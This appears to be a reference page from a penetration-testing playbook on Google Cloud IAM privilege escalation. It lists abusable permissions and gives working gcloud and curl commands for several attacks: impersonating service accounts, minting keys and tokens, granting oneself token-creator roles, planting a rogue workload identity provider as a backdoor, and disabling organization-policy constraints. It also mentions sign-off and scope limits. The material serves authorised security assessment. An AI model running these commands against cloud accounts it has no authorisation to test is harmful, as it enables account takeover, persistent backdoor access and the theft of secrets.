
# Cloud GCP IAM & Identity — Privilege Escalation & Org Policy

**Operator-provisioned tools:** check `command -v gcloud`. These commands are absent from the Exegol
FULL image; if missing in the assigned pod, hand back the exact prerequisite. Workers never install
tools (core.md §5).

Scope list and ROE/severity caveats live in `references/iam-enumeration-primer.md` (and `cloud-gcp-methodology`). Companion references: `references/iam-enumeration-primer.md`.

## IAM Privilege Escalation Patterns

Core IAM permissions — plus resource-specific create/launch pairs with
`iam.serviceAccounts.actAs` — drive most GCP privesc. Enumerate what you
hold via `testIamPermissions`/Cloud Asset (`references/iam-enumeration-primer.md` § IAM & Org-Policy Enumeration), then cross this list:

| Permission(s) | Effect |
|---|---|
| `iam.serviceAccountKeys.create` | Mint a long-lived private key for any SA; authenticate as it directly |
| `iam.serviceAccounts.getAccessToken` | Request a short-lived OAuth access token for any SA via impersonation |
| `iam.serviceAccounts.signBlob` | Have Google sign arbitrary bytes with the SA's key — forge JWT assertions, sign GCS URLs |
| `iam.serviceAccounts.signJwt` | Have Google sign a well-formed JWT as the SA |
| `iam.serviceAccounts.implicitDelegation` | Chain through an intermediate SA to mint a token for a third SA that doesn't directly trust you |
| `iam.serviceAccounts.getOpenIdToken` | Mint an OIDC identity token asserting the SA's identity (Cloud Run/IAP/Endpoints auth) |
| `iam.serviceAccounts.setIamPolicy` | Grant yourself `roles/iam.serviceAccountTokenCreator` on any SA — bootstraps every row above |
| `iam.serviceAccounts.actAs` | Attach an SA to a resource; combine with a launch permission to run code as it — GCP's `iam:PassRole` analog |
| `iam.roles.update` | Add permissions directly to a custom role already assigned to you |
| `iam.roles.create` + `iam.serviceAccounts.setIamPolicy` | Define an arbitrary permission set, then bind it to yourself or a controlled SA |
| `resourcemanager.{organizations,folders,projects}.setIamPolicy` | Rewrite the IAM policy at any hierarchy level — grant yourself Owner and inherit down |
| `orgpolicy.policy.set` | Disable a boolean Org Policy constraint blocking another escalation path |
| `cloudkms.cryptoKeys.setIamPolicy` | Grant yourself decrypt access to a KMS key protecting other secrets |
| `secretmanager.secrets.setIamPolicy` | Grant yourself `secretAccessor` on a secret |

### Custom-role self-escalation

**`iam.roles.update`** (+ `iam.roles.get`) — add a permission to a custom
role already assigned to you:

```bash
gcloud iam roles update <ROLE_NAME> --project <PROJECT_ID> --add-permissions <PERMISSION>
```

**`iam.roles.create`** + **`iam.serviceAccounts.setIamPolicy`** — define a
new custom role at project or org scope with whatever permission set you
want, then bind it:

```bash
gcloud iam roles create <ROLE_ID> --project=<PROJECT_ID> \
  --title="<title>" --permissions="permission1,permission2,permission3"
```

### Service-account impersonation primitives

**`iam.serviceAccounts.getAccessToken`** (+ `.get`) — request an OAuth
token for a more-privileged SA:

```bash
gcloud --impersonate-service-account="victim@${PROJECT_ID}.iam.gserviceaccount.com" \
  auth print-access-token
```

**`iam.serviceAccountKeys.create`** — mint a downloadable private key,
usable indefinitely until revoked:

```bash
gcloud iam service-accounts keys create --iam-account <victim-sa> /tmp/key.json
gcloud auth activate-service-account --key-file=/tmp/key.json
```

**`iam.serviceAccounts.implicitDelegation`** — if SA **A** has this
permission on SA **B**, and **B** has `getAccessToken` on SA **C**, A can
mint a token for C through the delegation chain:

```bash
curl -X POST \
  'https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/'"${TARGET_SA}"':generateAccessToken' \
  -H 'Authorization: Bearer '"$(gcloud auth print-access-token)" \
  -H 'Content-Type: application/json' \
  -d '{"delegates":["projects/-/serviceAccounts/'"${DELEGATE_SA}"'"],
       "scope":["https://www.googleapis.com/auth/cloud-platform"]}'
```

**`iam.serviceAccounts.getOpenIdToken`** — mint a Google-signed OIDC token
asserting the SA's identity, for services that authenticate via ID token
(Cloud Run, Cloud Run functions, Identity-Aware Proxy, Cloud Endpoints):

```bash
gcloud auth activate-service-account --key-file=/path/to/svc_account.json
gcloud auth print-identity-token "${ATTACK_SA}@${PROJECT_ID}.iam.gserviceaccount.com" \
  --audiences=https://example.com
curl -H "Authorization: Bearer <id_token>" https://some-cloud-run-uc.a.run.app
```

**`iam.serviceAccounts.setIamPolicy`** — grant yourself
`roles/iam.serviceAccountTokenCreator` (and `roles/iam.serviceAccountUser` if
needed) over any SA, unlocking every impersonation path above:

```bash
gcloud iam service-accounts add-iam-policy-binding "${VICTIM_SA}@${PROJECT_ID}.iam.gserviceaccount.com" \
  --member="user:you@domain.com" --role="roles/iam.serviceAccountTokenCreator"
```

### `iam.serviceAccounts.actAs` + confused-deputy launch (generalized pattern)

`iam.serviceAccounts.actAs` is inert alone: it only matters combined with a
**second** permission that launches/creates a resource which then executes
with that SA attached. The shape is always: **attach a privileged SA to a resource you
can create or update, get code execution or output under that SA's
identity.**

```bash
# Example: attach a privileged SA to a Compute Engine VM you can create,
# then read its metadata-server OAuth token from inside the instance
gcloud compute instances create privesc-vm \
  --service-account=<privileged-sa>@<project>.iam.gserviceaccount.com \
  --scopes=cloud-platform
```

The same shape repeats for Cloud Functions/Cloud Run deployment,
`cloudbuild.builds.create` (Cloud Build worker runs as an SA and executes an
attacker-supplied build config). `deploymentmanager.deployments.create` needs no
`actAs`: templates run as a service agent (below). The full
per-service launch-permission catalog lives in `references/compute-engine.md`,
`references/compute-appengine-cloudrun.md`, `references/serverless-functions.md` and
`references/pipelines-build-deploy.md`.

### Service agents: code you deploy inherits Google-managed reach

**Assumption:** a Google-managed identity only does its service's own work, so its grants are
not the caller's. **Signal:** you can deploy code or submit jobs (Apigee proxy, Vertex job,
Deployment Manager template) and the policy holds `service-<PROJECT_NUMBER>@` members with agent
roles. **Where:** project, folder and organization policy:

```bash
gcloud projects get-iam-policy <PROJECT_ID> --format=json \
 | jq -r '.bindings[] | .role as $r | .members[] | select(test("service-[0-9]+@|@cloudservices")) | [$r,.] | @tsv'
gcloud iam roles describe <ROLE> --format='value(includedPermissions)'
```

Look for `iam.serviceAccounts.actAs`/`getAccessToken`, `*.setIamPolicy`, secret access and
storage or BigQuery reads that your own identity lacks. **Test:** read first; then, with
sign-off, the smallest operation that runs as the agent (one job or proxy reading one thing),
removed after. It needs that service's create or deploy permission, often with no `actAs` on the
agent. **Proof:** the audit entry or the metadata server names the agent, and it read what you
could not. **Not it:** a listed agent no operation of yours runs as; a job that runs as an
account you chose (that is `actAs`, above). **Siblings:** Deployment Manager (the Google APIs
Service Agent, Editor), Agent Engine (`references/firebase-dataml.md`).

### A resource that signs in as a named account

**Signal:** you may set both a URL and the service account it authenticates to it with (an Eventarc
pipeline).
**Test:** with sign-off, whether `actAs` is checked. Point the URL at your own listener, choose the
OIDC token (its audience is your URL; the OAuth one works on Google's APIs), and name an account you
have no `actAs` on, then the service agent
`service-<PROJECT_NUMBER>@gcp-sa-<service>.iam.gserviceaccount.com`; where the console refuses the
name, set it in the request through your proxy. A pipeline sends the token only with an event:
enroll it on a test bus and publish one.
**Proof:** the token's `email` claim names that account. Read no more of it, send the token nowhere
else, and delete the pipeline, enrollment and bus.

### Federation provider administration reaches every account the pool does

**Assumption:** only the identity providers the organization set up can enter a workload
identity pool. **Signal:** a service account or resource grants a `principalSet://` or
`principal://` of a pool, and an identity you hold administers its providers
(`roles/iam.workloadIdentityPoolAdmin`). **Where:** `gcloud iam workload-identity-pools
providers list --location=global --workload-identity-pool=<POOL>`; service-account policies with
`roles/iam.workloadIdentityUser`; pool principals granted directly in resource policies.
**Test:** `testIamPermissions` for `iam.workloadIdentityPoolProviders.create` and `.update`.
**Proof** (a standing backdoor until removed: sign-off, a new provider only, since editing a live
one breaks its pipeline):

```bash
gcloud iam workload-identity-pools providers create-oidc assess-probe --location=global \
  --workload-identity-pool=<POOL> --issuer-uri=https://<issuer> --jwk-json-path=jwks.json \
  --attribute-mapping=google.subject=assertion.sub,attribute.repository=assertion.repository
```

With the keys uploaded, no issuer has to be hosted. Sign a JWT, exchange it at
`https://sts.googleapis.com/v1/token`, call `generateAccessToken` on the one account the
sign-off names, delete the provider. Your
provider asserts any `sub` and attribute, and principals are scoped to the pool, not to the
provider, so a binding to one subject is reachable too. **Not it:**
`constraints/iam.workloadIdentityPoolProviders` limiting issuers; a pool nothing is bound to.
**Siblings:** workforce pools; a wildcard binding needs no administration at all
(`references/iam-enumeration-primer.md`).

### Resource-hierarchy IAM policy hijack

**`resourcemanager.organizations.setIamPolicy`** /
**`.folders.setIamPolicy`** / **`.projects.setIamPolicy`** — same
exploitation shape as `iam.serviceAccounts.setIamPolicy`: rewrite the IAM
policy at that hierarchy level and inherit the granted role down into every
resource beneath it.

### Generic patterns worth grepping for

- **`*.setIamPolicy`** on any resource-specific permission (e.g.
  `cloudfunctions.functions.setIamPolicy`) can grant a principal invocation
  access to a code-executing resource — if that resource already runs as a
  privileged SA, this can reach privileged execution *without* needing
  `iam.serviceAccounts.actAs` at all.
- **`*.create` / `*.update`** becomes an escalation primitive paired with
  `iam.serviceAccounts.actAs` on an attachable SA and an execution path for
  attacker-controlled code, or where the service runs that code as its own
  service agent (above).
- **`*ServiceAccount*`** permissions are not interchangeable:
  `compute.instances.setServiceAccount` (which SA a VM uses) and
  `iam.serviceAccounts.actAs` (whether you're allowed to attach it) are
  separate checks — confirm both before assuming a resource-specific
  permission alone is exploitable.

## Organization Policy Abuse

Org Policy constraints are guardrails layered on top of IAM — they
constrain *how* resources can be configured, not *who* has access.

**`orgpolicy.policy.set`** — disable enforcement of any boolean constraint:

```bash
gcloud resource-manager org-policies describe <constraint> [--folder|--organization|--project <id>]
gcloud resource-manager org-policies disable-enforce <constraint> [--folder|--organization|--project <id>]
```

Example: `constraints/appengine.disableCodeDownload`, if enforced, blocks
downloading previously uploaded App Engine source — disabling it reopens
that download path.

**`orgpolicy.policy.set` + `iam.serviceAccounts.actAs`** — bypass
**`iam.disableCrossProjectServiceAccountUsage`** (enforced by default on the
project *containing* the SA) to attach a service account from one project to
a resource in another project you control, then escalate through the
`actAs` launch pattern above cross-project:

```bash
# Check first (note --effective for inherited policy)
gcloud resource-manager org-policies describe constraints/iam.disableCrossProjectServiceAccountUsage \
  --project=<sa-project> --effective

gcloud resource-manager org-policies disable-enforce \
  iam.disableCrossProjectServiceAccountUsage --project=<sa-project>
```

## Resource Manager — Default Access & Project Control

- **Default access on org creation**: every domain user gets
  `Billing Account Creator` (`billing.accounts.create` +
  `resourcemanager.organizations.get`) and `Project Creator`
  (`resourcemanager.organizations.get` + `resourcemanager.projects.create`);
  creating a project auto-grants the creator **Owner** on it.
- **Project migration** — `roles/resourcemanager.projectCreator` +
  `roles/resourcemanager.projectMover` moves an org-less project into an
  organization; moving a project *between* organizations requires Google
  Cloud support.

## Next steps

- Per-service `actAs`+launch confused-deputy catalog → `references/compute-engine.md`, `references/compute-appengine-cloudrun.md`, `references/serverless-functions.md`
- Deployment Manager/Cloud Build `actAs` chains → `references/pipelines-build-deploy.md`; Workflows/Scheduler → `references/pipelines-orchestration.md`; Pub/Sub → `references/storage-data.md`
- BigQuery/Bigtable/Cloud SQL data access via impersonated SA → `references/databases.md`; GCS → `references/storage-data.md`
- Cloud Audit Logs / SCC coverage for these actions → `references/security-detection-scc-logging.md`
- Domain-wide-delegation abuse targeting Gmail/Drive/Admin SDK → `references/workspace-pivoting-persistence.md`
- Cloud GCP Identity Abuse — Cloud Identity, OAuth/IAP, API Keys, Domain-Wide Delegation → `references/identity-oauth.md`
- A chain that a perimeter, IAM Condition, deny policy or PAB should stop → `references/iam-guardrails.md`
- Cloud GCP KMS & Secret Manager → `references/kms-secrets.md`
